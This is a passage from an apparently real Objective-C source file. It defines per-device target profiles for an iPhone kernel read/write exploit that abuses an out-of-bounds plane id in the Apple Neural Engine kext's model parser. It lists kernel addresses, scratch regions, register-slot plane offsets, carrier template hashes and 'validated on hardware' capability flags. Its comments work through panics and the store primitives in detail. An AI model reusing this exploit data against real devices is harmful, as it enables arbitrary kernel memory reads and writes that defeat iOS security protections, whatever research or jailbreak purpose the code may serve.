         * loads on 24A446 and ZERO on 24B156, so a row derived from the
         * 24B156 layout inherits a 0 here and the kext then walks a NULL.
         * That is exactly what happened on an iPhone12,3 on 2026-12-27:
         * WRITE VERIFY reported STORES, EXACT_SCRATCH and READ_SETUP both
         * reached READY, and the first kread64 panicked at
         * 0xfffffff00894fc2c -- `ldr x0,[x19,#0x2710]` returning 0, then
         * `ldr w8,[x0,#0x48]` with far=0x48, x19 the forged context.  Every
         * other 24A-era row in this table already carries 0x2710
         * (iphone19,2-24A446, iphone19,4-24A94425); the field is gone again by
         * 24B156 and 24C65.  It is not Duo-specific -- it is 24A-era.
         * READ_SETUP writes aux here and the envelope at +0x2718; on the H12
         * route aux is relay+0x28, so the kext's `ldr w8,[x0,#0x48]` lands on
         * relay+0x70, the gate word H12_COUNT already reports. */
        .readPostObjectLinkOffset = 0x2710,
        /* Saved x26, not the saved x27 these rows inherited from 24B156.
         * The read sink pair picks which saved register of the consumer's
         * frame the out-of-bounds plane id overwrites, and the two kexts
         * restore the result pointer they store the halves through from
         * different registers -- the same per-kext split as the max store:
         *     10.102.4 / 24B156  str w9,[x27,#0x48]  0xfffffff0089414dc
         *     10.19.6  / 24A446  str w9,[x26,#0x48]  0xfffffff00894fc78
         * Both kexts carry the same thirteen paired +0x48/+0x90 result stores
         * and differ in the register of exactly that one; every other pair
         * uses the identical register in both.  Both consumer prologues are
         * identical (stp x28,x27,[sp,#-0x60]! down to x20/x19, sub sp,#0x1f0),
         * so saved x27 is at frame+0x198 and saved x26 at frame+0x1a0 -- two
         * plane ids apart.  Hence 235 -> x27 and 237 -> x26.  Saved x19 at
         * frame+0x1d8 is plane 251, which is what readContextLowPlane has
         * always been, so the arithmetic checks out against a known-good pair.
         * WHAT THIS FIXES: with 235/236 a device run on 2026-12-27 reached
         * kread64 with no panic, the carrier took the pinned post-store
         * refusal (ANE 53, underlying 1, stage 4), and the relay was untouched
         * -- observed == baseline at +0x48/+0x90, so the result store landed
         * on x27, a register this kext never reloads the sink from.
         * PROVEN ON HARDWARE 2026-12-27 at 237/238: kread64 returned real
         * kernel text and the full proof passed, which is what granted
         * iphone12,3-24A446 KRWCapabilityValidatedHWXCarriers. */
                /* THE NATIVE ZERO CARRIER DOES NOT STORE ON ANE 10.19.6, so a requested
         * zero is issued through the read carrier's own
         * `str xzr,[x26,#0xa0]` instead -- already listed in krw.m as one of
         * the six qwords that carrier touches -- by biasing the forged sink
         * down 0xa0.  No new plane, register or template: the sink pair below
         * is the one proven on hardware.
         *
         * WHY NOT REPAIR THE NATIVE CARRIER.  Its plane pair 105/106 is right
         * on both kexts.  The out-of-bounds store is `str w16,[x1]` with
         * `x1 = parser_sp + 0xfc + plane*4`, byte-identical in both, and the
         * parser prologue (`sub sp,sp,#0x250`, `stp x29,x30,[sp,#0x50]`) is
         * 9/9 identical words, so 105/106 lands on the parser's saved x29 in
         * both and `stur xzr,[x29,#-0x80]` is the store in both -- all seven
         * such instructions in each kext pair 1:1 and all fourteen use x29.
         * What differs is whether that store is REACHED.  It sits inside the
         * per-record loop behind a predicate; 10.102.4 gates it with
         *     ldrb w12,[x12] ; and w11,w11,w12 ; tbz w11,#0
         * where the extra AND carries a per-kind override that forces the
         * branch for kind-1 records regardless of the gate byte, and 10.19.6
         * has no counterpart -- it reuses w11 as the record pointer, so the
         * switch result cannot survive into the predicate.  The max store, by
         * contrast, sits OUTSIDE that loop and is reached even with an empty
         * record list, which is exactly why every raise works on this build
         * and every lowering fails.  Nothing in an HWX can supply the missing
         * instruction.
         *
         * WHAT THIS TOUCHES, relative to the cleared qword T: T-0xa0, T-0x98
         * (raised to a sentinel to satisfy the one guard that is not ours),
         * T-0x58, T-0x10, T+0x08 and T+0x20, from the same six-qword set the
         * read path already snapshots and restores around the relay.
         * NOT YET PROVEN ON HARDWARE: ZERO_PROBE decides it. */
        /* ANE 10.19.6 answers every max load accepted-unpinned, never with the
         * pinned post-store refusal the carriers were built against: 285 of 285
         * in the 2026-12-27 passing run.  The store lands regardless, which
         * that run proves end to end.  This is a fact about the kext, so it
         * holds for both A13 rows on this build. */
        .cleanLoadIsPinnedOutcome = 1,
        .zeroViaReadSinkBias = 0xa0,
.readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 3,
        .readTemplate = "read_h12_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "d877368e572f5f2fb95f4a4597ad199b2cae84e4f7d574418e3272fc045bd20b",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        /* Plane 93/94, not the 91/92 these rows were first given.  The pair
         * selects WHICH saved register of the HWX parser's frame the
         * out-of-bounds plane id overwrites, and the two kexts restore their
         * max-store pointer from different registers:
         *     24B156 / 10.102.4  0xfffffff008943a68  ldr x8,[x25] ... str x8,[x25]
         *     24A446 / 10.19.6   0xfffffff00895253c  ldr x8,[x24] ... str x8,[x24]
         * The parser prologue puts saved x25 at F+0x18 and saved x24 at F+0x20
         * (stp x26,x25,[sp,#0x10] / stp x24,x23,[sp,#0x20] after
         * stp x28,x27,[sp,#-0x60]!, with F = parser_sp + 0x250), and the plane
         * lands at parser_sp + 0xfc + plane*4.  So plane 91 -> F+0x18 = saved
         * x25 and plane 93 -> F+0x20 = saved x24.  91/92 is therefore correct
         * for 10.102.4 and wrong for 10.19.6: copied onto this row it aimed the
         * target address at a register this build's max store never reads,
         * while corrupting one it uses live.  93/94 is already what the
         * iPhone19,x rows on this same kext family ship.
         * THE CARRIER BODY IS NOT THE PROBLEM, which an earlier revision of
         * this comment got wrong at length.  A device probe on 2026-12-27
         * issued this exact write_max_template with the READ carrier's in-range
         * sink planes 235/236 substituted for the write pair, so the kext
         * parsed and walked the real body with no out-of-bounds store: it did
         * not panic, and colorOperationGraph logged "Num root nodes 13" five
         * times for it (against 11 for the zero carrier).  The
         * 13 roots that appear in the panic register set as x22 == x23 == 0xd
         * are therefore a normal walk this kext completes, not an overrun, and
         * the seed/capacity reading built on them is withdrawn.  The carrier
         * was rejected after the store, which is the designed outcome on a
         * zeroMapCount == 1 row -- krw.m calls expectedFailResult for exactly
         * that -- so "loaded=0" in the probe log is a pass, not a failure.
         * The store is still a MAX, not an assignment:
         *     0xfffffff00895253c  ldr  x8, [x24]        ; *target
         *     0xfffffff008952540  ldr  x9, [x19, #0x1f0] ; the carried value
         *     0xfffffff008952548  csel x8, x8, x9, hi
         *     0xfffffff00895254c  str  x8, [x24]
         * so a value only lands where the target holds something smaller.
         * krw.m composes around that by zeroing first: bootstrapWrite64AtAddress
         * runs zero64AtAddress (plane 105/106 -> saved x29, hence the 0x80 bias
         * from 0xfffffff008952494 stur xzr,[x29,#-0x80]) and only then
         * write64MaxAtAddress.  procObj+0x1f0 is the last member the procedure
         * constructor zero-initialises (0xfffffff00895ed84), so the value has
         * to come from the carrier: write_max_template supplies it with one
         * op=1 host-only value record per procedure, at rt+0x0c64, rt+0x1c8c
         * and rt+0x2a6c.
         * NOT YET PROVEN ON HARDWARE: no run has issued this carrier at 93/94
         * and read the target back.  Until one does, the row stays without
         * KRWCapabilityValidatedHWXCarriers. */
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h12_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "f2bd0dbb4838a10763c8ba381cbedc551528b7c7dc40f285e0e1fd6e2fad16dc",
        .zeroMapCount = 1,
    },
    {
        // A20 Pro (iPhone19,2) on 27.0.1.  Every kernel address below comes
        // from the exact 24A446 arm64e.x1 release kernelcache.  The H16 ANE
        // parser's complete caller chain retains the H18 carrier geometry:
        // x26 at planes 237/238 for reads, x24 at 93/94 for UMAX, and x29 at
        // 105/106 for the bounded zero store.
        .identifier = "iphone19,2-24A446",
        .machine = "iPhone19,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e0000ULL,
        .traceRingBase = 0xfffffe000b9a5c68ULL,
        .traceRingCounter = 0xfffffe000b9bdc68ULL,
        // Final three page-aligned, zero-filled and unreferenced pages of the
        // anonymous writable prelink tail immediately before __LINKINFO.
        .scratchBase = 0xfffffe000b9e9000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab7c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b740128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b841030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b740218ULL,
        .bulkReadDataBase = 0xfffffe000b8412ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b740150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8411d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24A94425",
        .machine = "iPhone19,4",
        .build = "24A94425",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityValidatedHWXCarriers |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49e4000ULL,
        .traceRingBase = 0xfffffe000b9a9c68ULL,
        .traceRingCounter = 0xfffffe000b9c1c68ULL,
        // The final 0x3000 bytes of anonymous writable prelink padding.
        // Zword reports no owning fileset image; IDA maps it as the zeroed,
        // unreferenced tail immediately before __LINKINFO.
        .scratchBase = 0xfffffe000b9ed000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab80000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b744128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b845030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b744218ULL,
        .bulkReadDataBase = 0xfffffe000b8452ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b744150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8451d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // The 24A94425 caller dereferences this two-pointer pair after the ANE
        // parser returns: auxiliary state first, then target - 0x40.  Its
        // result object is x26, one saved-register slot after the legacy x27
        // sink used by 24B156.
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone19,4-24C65",
        .machine = "iPhone19,4",
        .build = "24C65",
        .capabilities = KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a6c000ULL,
        .traceRingBase = 0xfffffe000ba32690ULL,
        .traceRingCounter = 0xfffffe000ba4a690ULL,
        .scratchBase = 0xfffffe000ba47690ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000abf4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7cc130ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8cd008ULL,
        .hostVMInfo64Size = 0x1a0,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 11,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 0,
        .writeHighPlane = 0,
        .exactBindVectorOffset = 0,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
};

const KRWTargetProfile *KRWTargetProfileFind(NSString *machine,
                                             NSString *build) {
    for (size_t i = 0; i < sizeof(kProfiles) / sizeof(kProfiles[0]); ++i) {
        const KRWTargetProfile *profile = &kProfiles[i];
        if ([machine isEqualToString:@(profile->machine)] &&
            [build isEqualToString:@(profile->build)]) {
            return profile;
        }
    }
    return NULL;
}

NSString *KRWTargetProfileName(const KRWTargetProfile *profile) {
    return profile ? @(profile->identifier) : @"unsupported";
}
